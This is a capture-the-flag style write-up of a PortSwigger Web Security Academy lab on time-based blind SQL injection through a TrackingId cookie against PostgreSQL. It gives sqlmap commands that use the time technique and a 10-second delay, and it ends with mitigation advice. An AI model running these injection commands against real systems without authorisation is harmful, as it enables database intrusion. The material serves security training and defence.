# PortSwigger Lab: Blind SQL Injection with Time Delays (SQLmap)

## Challenge Description
- Platform: PortSwigger Web Security Academy
- Category: SQL Injection (Blind)
- Difficulty: Practitioner
- Objective: Cause a 10-second delay in the server's response via a blind SQL injection vulnerability.

## Vulnerability Analysis
The application uses a `TrackingId` cookie for analytics and executes an SQL query containing its value. The query results are not returned, and the application does not respond differently on errors. However, since the query executes synchronously, a time-based injection can be used to trigger a delay. The DBMS is PostgreSQL.

## Exploitation Steps
1. The request was intercepted in Burp Suite, and the `TrackingId` parameter was tested using sqlmap.
2. Command for detecting the injection (specifying the parameter and DBMS):
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="TrackingId=<VALUE>; session=<SESSION>" -p "TrackingId" --batch --dbms=PostgreSQL --technique=T
   ```
3. Sqlmap detected the injection and generated a payload with `PG_SLEEP(5)`.
4. To solve the lab (requiring a 10-second delay), the command was run with the `--time-sec=10` flag:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="TrackingId=<VALUE>; session=<SESSION>" -p "TrackingId" --batch --dbms=PostgreSQL --technique=T --time-sec=10
   ```
5. The server responded with a 10-second delay, and the lab was marked as solved.

## Evidence

### SQLmap Blind Detection
![SQLmap Blind Detection](/sqlmap/screenshots/07-blind-detection.png)

### Lab Solved
![Lab Solved](/sqlmap/screenshots/08-blind-solved.png)

## Mitigation
To prevent blind SQL injection, the application must use parameterized queries (Prepared Statements) for all database interactions, including cookie processing. Additionally, restricting database user privileges and implementing a WAF to detect anomalous delays is recommended.